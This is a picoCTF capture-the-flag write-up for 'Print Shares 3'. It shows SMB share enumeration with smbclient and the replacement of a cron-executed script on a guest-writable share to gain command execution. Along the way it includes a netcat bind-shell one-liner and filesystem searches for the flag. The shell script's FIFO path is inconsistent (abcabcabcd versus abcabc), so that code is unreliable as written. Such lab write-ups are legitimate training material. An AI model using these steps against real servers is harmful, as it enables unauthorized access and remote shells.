# picoCTF - Print Shares 3

**Category**: General Skills
**Difficulty**: Hard

## Prompt

I accidentally left the debug script in place… Well, I think that's fine - No
one could possibly access my super secure directory

two printers are on &lt;port&gt;, one private, one public.

you can try $ nc -vz &lt;host&gt; &lt;port&gt; 

## Solution

We'll begin by scanning the target host:

    $ nc -vz <host> <port>
    Connection to <host> (<ipv4) <port> port [tcp/*] succeeded!

Now that we have an IP address, and a port, let's try listing the printer shares
on that host using `smbclient`:

    $ smbclient -L <ipv4> -p <port> -N
        Sharename       Type      Comment
        ---------       ----      -------
        shares          Disk      Public Share With Guests
        secure-shares   Disk      Printer for internal usage only
        IPC$            IPC       IPC Service (Samba 4.19.5-Ubuntu)
    SMB1 disabled -- no workgroup available

We see that there are two shares, `shares` and `secure-shares`. Let's start by
connecting to the public share:

    $ smbclient //<ipv4>/shares -p <port> -N
    Try "help" to get a list of possible commands.
    smb: \>

Once we're connected, let's take a look at the contents on this directory:

    smb: \> ls
      .                                   D        0  Thu Jun 11 01:43:01 2026
      ..                                  D        0  Thu Jun 11 01:43:01 2026
      script.sh                           N       73  Wed Feb  4 16:22:17 2026
      cron.log                            N      215  Thu Jun 11 01:47:02 2026

		65536 blocks of size 1024. 58224 blocks available

We can see two files: `script.sh`, and `cron.log`. Let's start by viewing the
contents of `script.sh`:

    smb: \> more script.sh

It's a very short script with the following code:

    #!/bin/bash
    # this script runs every minute
    echo "Health Check: $(date)"

If we look at the `cron.log` file, we see that it contains multiple lines
containing the text output by the `script.sh` file. It may be possible to upload
a new `script.sh` that contains arbitrary commands to execute every minute.
Let's write a script to do something simple to test out this strategy. We'll
write an `exploit.sh` script containing the following commands:

    #!/bin/bash
    ls

Make sure to give it execute permissions.

Once we have the script ready, we can reconnect to the server and upload the
file using the `put` command:

    smb: \> put exploit.sh script.sh

Note that it is important to name the file `script.sh` on the server so that
`cron` will properly execute it.

After waiting about a minute, we can check the contents of `cron.log` to see
the output of our script! Now that we know our strategy works, let's write a
script to open up a bash shell on the remote machine that we can connect to:

    #!/bin/bash

    mkfifo /tmp/abcabcabcd 2>&1
    echo "mkfifo -> $?"
    cat /tmp/abcabc | /bin/sh -i 2>&1 | nc -l 0.0.0.0 11111 > /tmp/abcabc

This opens up an `nc` server on port 11111. When we connect to the server and
send it input, that input will be output to `/tmp/abcabc` (the FIFO we created).
This input is then sent to `/bin/sh` via the `cat /tmp/abcabc`, and that output
is piped into `nc`, which sends it back to our client. With this, we should be
able to gain full mobility on the remote server. Note that the `echo` statement
is there to notify us on whether the `mkfifo` command succeeded.

After we've uploaded it and a minute has passed, we can check `cron.log` to see
if the operation succeeded:

    mkfifo -> 0
    /challenge/shares/script.sh: line 5: nc: command not found

Unfortunately, it appears that the `nc` command is not available on this
machine. One of the problems we are currently facing is that we don't exactly
know what it is that we are looking for. Let's write a script to list the
contents of some notable directories as well as search for a file containing the
word `flag` in its name.

    #!/bin/bash

    ls . .. ~ /
    find / -name \*flag\* 2>/dev/null

After waiting another minute or so, we can check the `cron.log` file. There is a
lot of output, but one line sticks out in particular:

    /challenge/secure-shares/flag.txt

This is the flag file we were looking for! All that's left is to write one more
script to output its contents:

    #!/bin/bash
    
    cat /challenge/secure-shares/flag.txt

After uploading this file and waiting another minute, we check `cron.log` one
last time to found our flag.

**SOLVED**

## Notes

NONE
